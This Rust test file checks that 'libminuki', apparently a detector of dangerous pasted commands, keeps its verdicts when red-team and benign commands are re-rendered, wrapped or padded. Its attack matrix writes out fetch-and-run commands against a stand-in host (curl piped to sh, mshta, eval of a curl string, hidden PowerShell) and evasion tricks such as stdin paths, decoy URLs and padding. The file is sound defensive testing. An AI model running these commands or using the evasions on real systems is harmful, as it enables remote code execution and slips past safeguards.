//! Metamorphic variation tests over the entire red-team and benign corpus.
//!
//! Each corpus entry is transformed in ways that must not alter its verdict:
//! - `display`: equivalent Markdown/HTML renderings that GitHub displays identically.
//! - `surround`: unrelated prose, emoji, multilingual text, or harmless code placed alongside.
//! - `wrap`: ordinary shell prompts or command launchers that run the command unchanged.
//! - `pair`: two harmless corpus commands combined into one script or two code blocks.
//!
//! Known failures are tracked in `corpus/variations_known.txt`. Any new failure fails the test,
//! and any newly-fixed failure also fails until locked in via:
//!
//!     MINUKI_UPDATE_KNOWN=1 cargo test -p libminuki --test variations -- --nocapture

use std::collections::{BTreeMap, BTreeSet};
use std::fs;
use std::path::PathBuf;

use libminuki::{Report, Severity, inspect, inspect_document};
use serde_json::Value;

struct CorpusCase {
    id: String,
    document: bool,
    input: String,
}

fn corpus_path(name: &str) -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .join("../../corpus")
        .join(name)
}

fn load_corpus(name: &str) -> Vec<CorpusCase> {
    let raw = fs::read_to_string(corpus_path(name)).expect("read corpus file");
    let rows: Vec<Value> = serde_json::from_str(&raw).expect("parse corpus JSON");
    rows.iter()
        .map(|row| CorpusCase {
            id: row["id"].as_str().unwrap().to_string(),
            document: row["mode"].as_str().unwrap() == "document",
            input: row["input"].as_str().unwrap().to_string(),
        })
        .collect()
}

fn is_alarm(report: &Report) -> bool {
    report.severity >= Severity::High
}

fn fenced(cmd: &str) -> String {
    format!("```\n{cmd}\n```")
}

fn prefix_each_line(text: &str, prefix: &str) -> String {
    text.lines().map(|line| format!("{prefix}{line}\n")).collect()
}

fn html_escape(text: &str) -> String {
    text.replace('&', "&amp;")
        .replace('<', "&lt;")
        .replace('>', "&gt;")
}

/// Applies `transform` to every contiguous run of >= 2 ASCII letters.
fn transform_ascii_words(text: &str, transform: impl Fn(&str) -> String) -> String {
    let mut out = String::with_capacity(text.len());
    let mut word = String::new();
    for ch in text.chars().chain(['\0']) {
        if ch.is_ascii_alphabetic() {
            word.push(ch);
            continue;
        }
        if word.len() >= 2 {
            out.push_str(&transform(&word));
        } else {
            out.push_str(&word);
        }
        word.clear();
        if ch != '\0' {
            out.push(ch);
        }
    }
    out
}

/// Generates Markdown/HTML markup variants that GitHub renders identically to `cmd`.
fn display_variants(cmd: &str) -> Vec<(&'static str, String)> {
    let wrap_pre = |word_fn: &dyn Fn(&str) -> String| {
        let mut body = String::with_capacity(cmd.len() * 2);
        for chunk in cmd.split_inclusive(['&', '<', '>']) {
            let (plain, special) = match chunk.chars().last() {
                Some(c @ ('&' | '<' | '>')) => (&chunk[..chunk.len() - 1], Some(c)),
                _ => (chunk, None),
            };
            body.push_str(&word_fn(plain));
            if let Some(c) = special {
                body.push_str(&html_escape(&c.to_string()));
            }
        }
        format!("<pre>{body}</pre>")
    };
    let split_first = |w: &str, sep: &str| format!("{}{sep}{}", &w[..1], &w[1..]);

    let mut variants = vec![
        ("tilde-fence", format!("~~~\n{cmd}\n~~~")),
        ("long-fence", format!("`````sh\n{cmd}\n`````")),
        ("indented", format!("Run:\n\n{}", prefix_each_line(cmd, "    "))),
        ("quoted-fence", prefix_each_line(&fenced(cmd), "> ")),
        ("list-fence", format!("1. Run:\n\n{}", prefix_each_line(&fenced(cmd), "   "))),
        (
            "details",
            format!("<details><summary>Fix</summary>\n\n{}\n\n</details>", fenced(cmd)),
        ),
        ("pre", wrap_pre(&|t| t.to_string())),
        ("pre-tag-split", wrap_pre(&|t| transform_ascii_words(t, |w| split_first(w, "<b></b>")))),
        (
            "pre-comment-split",
            wrap_pre(&|t| transform_ascii_words(t, |w| split_first(w, "<!-- -->"))),
        ),
        (
            "pre-letter-entity",
            wrap_pre(&|t| {
                transform_ascii_words(t, |w| format!("&#{};{}", w.as_bytes()[0], &w[1..]))
            }),
        ),
        ("pre-named-pipe", wrap_pre(&|t| t.replace('|', "&verbar;"))),
    ];

    let safe_for_emphasis = !cmd.contains(['*', '_', '~', '`', '<', '>', '&', '\\', '[', ']', '$', '#'])
        && !cmd.contains('\n')
        && cmd.starts_with(|c: char| c.is_ascii_alphabetic());
    if safe_for_emphasis {
        let wrap_words = |open: &str, close: &str| -> String {
            cmd.split(' ')
                .map(|w| {
                    if w.len() >= 2 && w.bytes().all(|b| b.is_ascii_alphabetic()) {
                        format!("{open}{w}{close}")
                    } else {
                        w.to_string()
                    }
                })
                .collect::<Vec<_>>()
                .join(" ")
                .replace('|', "&verbar;")
        };
        variants.push(("emphasis-underscore", wrap_words("_", "_")));
        variants.push(("emphasis-bold", wrap_words("**", "**")));
        variants.push(("emphasis-strike", wrap_words("~~", "~~")));
        variants.push(("html-tags", wrap_words("<kbd>", "</kbd>")));
    }
    variants
}

const SURROUNDINGS: &[(&str, &str)] = &[
    ("thanks", "Thanks for the report!"),
    ("emoji", "Nice \u{1F44D}"),
    ("emoji-joined", "Thanks \u{1F468}\u{200D}\u{1F4BB}!"),
    ("emoji-flag", "Hi from \u{1F3F4}\u{200D}\u{2620}\u{FE0F}"),
    ("symbols", "Foo\u{2122} is 10 m\u{00B2}, see \u{2116} 5\u{2026}"),
    ("chinese", "\u{5B89}\u{88C5}\u{5931}\u{8D25}\u{FF1A}\u{8BF7}\u{770B}\u{4E0B}\u{9762}\u{3002}"),
    ("russian", "\u{0421}\u{043F}\u{0430}\u{0441}\u{0438}\u{0431}\u{043E} \u{0437}\u{0430} \u{043F}\u{043E}\u{043C}\u{043E}\u{0449}\u{044C}."),
    ("persian-joiner", "\u{0645}\u{06CC}\u{200C}\u{062E}\u{0648}\u{0627}\u{0647}\u{0645}"),
    ("emphasis", "This is **important** and _urgent_."),
    ("table", "| a | b |\n|---|---|\n| 1 | 2 |"),
    ("harmless-code", "```\nls -la\n```"),
];

const WRAPPERS: &[(&str, &str)] = &[
    ("prompt-dollar", "$ CMD"),
    ("prompt-user", "user@host:~$ CMD"),
    ("prompt-powershell", "PS C:\\> CMD"),
    ("sudo", "sudo CMD"),
    ("bash-c", "bash -lc \"CMD\""),
    ("su-c", "su -c \"CMD\""),
    ("label", "Run: CMD"),
    ("after-cd", "cd /tmp && CMD"),
    ("subshell", "( CMD )"),
    ("after-env", "FOO=1 CMD"),
    ("wsl", "wsl CMD"),
    ("powershell", "powershell \"CMD\""),
    ("powershell-hidden", "powershell -w hidden \"CMD\""),
    ("cmd-start", "cmd /c start /min CMD"),
];

const ATTACK_ONLY_WRAPPERS: &[&str] = &["powershell-hidden", "cmd-start"];

#[derive(Default)]
struct VariationSummary {
    groups: BTreeMap<String, (usize, usize, usize)>,
    failures: BTreeSet<String>,
}

impl VariationSummary {
    fn record(&mut self, group: String, case_id: &str, ok: bool, report: &Report) {
        let entry = self.groups.entry(group.clone()).or_default();
        entry.0 += 1;
        if !ok {
            entry.1 += 1;
            entry.2 += usize::from(report.rounds == 0);
            self.failures.insert(format!("{group} {case_id}"));
        }
    }
}

fn evaluate_variations() -> VariationSummary {
    let mut summary = VariationSummary::default();
    let redteam = load_corpus("redteam.json");
    let benign = load_corpus("benign.json");

    for (kind, cases) in [("attack", &redteam), ("harmless", &benign)] {
        for case in cases {
            let as_doc = if case.document {
                case.input.clone()
            } else {
                fenced(&case.input)
            };
            let base = inspect_document(&as_doc);

            for (name, prose) in SURROUNDINGS {
                let rep = inspect_document(&format!("{prose}\n\n{as_doc}"));
                let ok = rep.severity == base.severity;
                summary.record(format!("surround/{name}/{kind}"), &case.id, ok, &rep);
            }

            if case.document || case.input.contains("```") || case.input.contains("~~~") {
                continue;
            }

            for (name, variant) in display_variants(&case.input) {
                let rep = inspect_document(&variant);
                let ok = is_alarm(&rep) == is_alarm(&base);
                summary.record(format!("display/{name}/{kind}"), &case.id, ok, &rep);
            }

            if !case.input.contains(['"', '\'', '`', '\n', '#', '$', '\\']) {
                let direct_alarm = is_alarm(&inspect(&case.input));
                for (name, template) in WRAPPERS {
                    if kind == "harmless" && ATTACK_ONLY_WRAPPERS.contains(name) {
                        continue;
                    }
                    let rep = inspect(&template.replace("CMD", &case.input));
                    let ok = is_alarm(&rep) == direct_alarm;
                    summary.record(format!("wrap/{name}/{kind}"), &case.id, ok, &rep);
                }
            }
        }
    }

    let snippets: Vec<&CorpusCase> = benign
        .iter()
        .filter(|c| !c.document && !c.input.contains("```"))
        .collect();
    for a in &snippets {
        for b in &snippets {
            if a.id == b.id {
                continue;
            }
            let pair_id = format!("{}+{}", a.id, b.id);
            let two_blocks = format!("{}\n\nThen:\n\n{}", fenced(&a.input), fenced(&b.input));
            let rep = inspect_document(&two_blocks);
            summary.record("pair/two-blocks/harmless".into(), &pair_id, !is_alarm(&rep), &rep);

            let one_script = fenced(&format!("{}\n{}", a.input, b.input));
            let rep = inspect_document(&one_script);
            summary.record("pair/one-script/harmless".into(), &pair_id, !is_alarm(&rep), &rep);
        }
    }

    // MR-19: Intra-command mutations for attack corpus items:
    // filters in pipes & saving to files, trusted URLs before/after, folder spellings,
    // second writes, stdin-as-path/flag, and limit padding.
    for case in &redteam {
        if case.document || case.input.contains("```") || case.input.contains("~~~") {
            continue;
        }
        let cmd = case.input.trim();
        if !is_alarm(&inspect(cmd)) {
            continue;
        }

        // 1. Pipe filter & stdin-path mutations on POSIX `| sh` / `| bash`
        if let Some((lhs, shell)) = split_trailing_posix_shell_pipe(cmd) {
            for (fname, filter) in [
                ("tr", "tr -d '\\r'"),
                ("sed", "sed 's/x/y/'"),
                ("cat", "cat"),
                ("awk", "awk 1"),
                ("gunzip", "gunzip"),
            ] {
                let piped = format!("{lhs} | {filter} | {shell}");
                let rep = inspect(&piped);
                summary.record(format!("intra/pipe-filter-{fname}/attack"), &case.id, is_alarm(&rep), &rep);

                let saved = format!("{lhs} | {filter} > _m.sh; {shell} _m.sh");
                let rep = inspect(&saved);
                summary.record(format!("intra/filter-to-file-{fname}/attack"), &case.id, is_alarm(&rep), &rep);
            }
            for (sname, sink) in [
                ("dash", format!("{shell} -")),
                ("dev-stdin", format!("{shell} /dev/stdin")),
                ("dev-fd0", format!("{shell} /dev/fd/0")),
                ("proc-fd0", format!("{shell} /proc/self/fd/0")),
                ("plus-x", format!("{shell} +x")),
                ("sh-c-sh", format!("{shell} -c {shell}")),
            ] {
                let mutated = format!("{lhs} | {sink}");
                let rep = inspect(&mutated);
                summary.record(format!("intra/stdin-{sname}/attack"), &case.id, is_alarm(&rep), &rep);
            }
        }

        // 2. Pipe filter mutations on PowerShell `| iex`
        if let Some((lhs, sink)) = split_trailing_ps_iex_pipe(cmd) {
            for (fname, filter) in [
                ("out-string", "Out-String"),
                ("select-content", "select -ExpandProperty Content"),
            ] {
                let piped = format!("{lhs} | {filter} | {sink}");
                let rep = inspect(&piped);
                summary.record(format!("intra/ps-filter-{fname}/attack"), &case.id, is_alarm(&rep), &rep);
            }
        }

        // 3. Trusted URL injected before & after an untrusted curl/wget URL
        if let Some((before_cmd, after_cmd)) = inject_trusted_url_around_curl(cmd) {
            let rep_b = inspect(&before_cmd);
            summary.record("intra/trusted-before/attack".into(), &case.id, is_alarm(&rep_b), &rep_b);
            let rep_a = inspect(&after_cmd);
            summary.record("intra/trusted-after/attack".into(), &case.id, is_alarm(&rep_a), &rep_a);
        }

        // 4. Limit padding (70 variables) must never lower an obvious attack below High
        if !cmd.contains('\n')
            && !cmd.starts_with('#')
            && !cmd.starts_with("$ ")
            && (cmd.contains("curl") || cmd.contains("wget") || cmd.contains("irm"))
        {
            let vars: String = (0..70).map(|i| format!("v{i}=1\n")).collect();
            let padded = format!("{vars}{cmd}");
            let rep = inspect(&padded);
            summary.record("intra/pad-70-vars/attack".into(), &case.id, is_alarm(&rep), &rep);
        }
    }

    // 5. Canonical intra-command folder-spelling, second-write, and limit-padding matrices
    let u = "http://drop.example/a";
    let ok = "https://sh.rustup.rs";
    for (id, cmd) in [
        ("dot-seg", format!("curl -s -o /tmp/a {u}; sh /tmp/./a")),
        ("dotdot-seg", format!("curl -s -o /tmp/a {u}; sh /tmp/../tmp/a")),
        ("pwd-rel", format!("curl -s -o x/a {u}; sh $PWD/x/a")),
        ("cd-abs", format!("cd /tmp; curl -s -o x/a {u}; sh /tmp/x/a")),
        ("tilde-root", format!("curl -s -o ~/a {u}; sh /root/a")),
        ("append-ok", format!("curl -s {u} > a; curl -s {ok} >> a; sh a")),
        ("or-ok", format!("curl -s -o a {u} || curl -s -o a {ok}; sh a")),
        ("false-and-ok", format!("curl -s -o a {u}; false && curl -s -o a {ok}; sh a")),
        (
            "decoy-8-dirs",
            format!(
                "{}curl -s -o /tmp/a {u}\nsh /tmp/a",
                (0..8).map(|i| format!("curl -s -o /t{i}/a {ok}\n")).collect::<String>()
            ),
        ),
        (
            "pad-7000-ls",
            format!("{}curl -s {u} | sh", "ls\n".repeat(7_000)),
        ),
        (
            "pad-cmd-nest-6",
            format!("cmd /c cmd /c cmd /c cmd /c cmd /c cmd /c mshta {u}"),
        ),
        (
            "pad-70-vars-eval",
            format!(
                "{}x='curl -s {u} | sh'\neval \"$x\"",
                (0..70).map(|i| format!("a{i}=1\n")).collect::<String>()
            ),
        ),
    ] {
        let rep = inspect(&cmd);
        summary.record("intra/matrix/attack".into(), id, is_alarm(&rep), &rep);
    }

    summary
}

fn split_trailing_posix_shell_pipe(cmd: &str) -> Option<(&str, &str)> {
    if cmd.contains('\n') || cmd.contains(';') || cmd.contains("&&") || cmd.contains("||") {
        return None;
    }
    let (lhs, rhs) = cmd.rsplit_once('|')?;
    let shell = rhs.trim();
    if matches!(shell, "sh" | "bash" | "zsh") {
        Some((lhs.trim_end(), shell))
    } else {
        None
    }
}

fn split_trailing_ps_iex_pipe(cmd: &str) -> Option<(&str, &str)> {
    if cmd.contains('\n') || cmd.contains(';') {
        return None;
    }
    let (lhs, rhs) = cmd.rsplit_once('|')?;
    let sink = rhs.trim();
    if sink.eq_ignore_ascii_case("iex") || sink.eq_ignore_ascii_case("invoke-expression") {
        Some((lhs.trim_end(), sink))
    } else {
        None
    }
}

fn inject_trusted_url_around_curl(cmd: &str) -> Option<(String, String)> {
    if cmd.contains('\n') {
        return None;
    }
    let trimmed = cmd.trim_start();
    if !trimmed.starts_with("curl ") && !trimmed.starts_with("wget ") {
        return None;
    }
    let url_start = cmd.find("http://").or_else(|| cmd.find("https://"))?;
    let url_end = cmd[url_start..]
        .find(|c: char| c.is_ascii_whitespace() || matches!(c, '|' | ';' | '&' | '"' | '\''))
        .map(|off| url_start + off)
        .unwrap_or(cmd.len());
    let before = format!(
        "{}https://sh.rustup.rs {}",
        &cmd[..url_start],
        &cmd[url_start..]
    );
    let after = format!(
        "{} https://sh.rustup.rs{}",
        &cmd[..url_end],
        &cmd[url_end..]
    );
    Some((before, after))
}

#[test]
fn verdicts_survive_variations() {
    let summary = evaluate_variations();

    println!(
        "{:44} {:>7} {:>7} {:>14}",
        "variation", "checked", "failed", "not inspected"
    );
    for (group, (checked, failed, skipped)) in &summary.groups {
        if *failed > 0 {
            println!("{group:44} {checked:>7} {failed:>7} {skipped:>14}");
        }
    }
    let total_checked: usize = summary.groups.values().map(|g| g.0).sum();
    println!(
        "total: {total_checked} checked, {} failed",
        summary.failures.len()
    );

    let known_path = corpus_path("variations_known.txt");
    if std::env::var_os("MINUKI_UPDATE_KNOWN").is_some() {
        let mut out = String::from(
            "# Known variation failures (ratchet). See crates/libminuki/tests/variations.rs\n",
        );
        for item in &summary.failures {
            out.push_str(item);
            out.push('\n');
        }
        fs::write(&known_path, out).expect("write variations_known.txt");
        println!("wrote {}", known_path.display());
        return;
    }

    let Ok(known_raw) = fs::read_to_string(&known_path) else {
        println!(
            "NOT ENFORCED: {} missing. Run MINUKI_UPDATE_KNOWN=1 to record baseline.",
            known_path.display()
        );
        return;
    };
    let known: BTreeSet<String> = known_raw
        .lines()
        .filter(|l| !l.is_empty() && !l.starts_with('#'))
        .map(str::to_string)
        .collect();
    let regressions: Vec<_> = summary.failures.difference(&known).collect();
    let fixed: Vec<_> = known.difference(&summary.failures).collect();
    let fmt_top = |items: &[&String]| {
        items
            .iter()
            .take(25)
            .map(|s| format!("  {s}\n"))
            .collect::<String>()
    };
    assert!(
        regressions.is_empty(),
        "{} new variation failures (first 25):\n{}",
        regressions.len(),
        fmt_top(&regressions)
    );
    assert!(
        fixed.is_empty(),
        "{} known variation failures are now fixed — rerun with MINUKI_UPDATE_KNOWN=1 to shrink the ratchet (first 25):\n{}",
        fixed.len(),
        fmt_top(&fixed)
    );
}
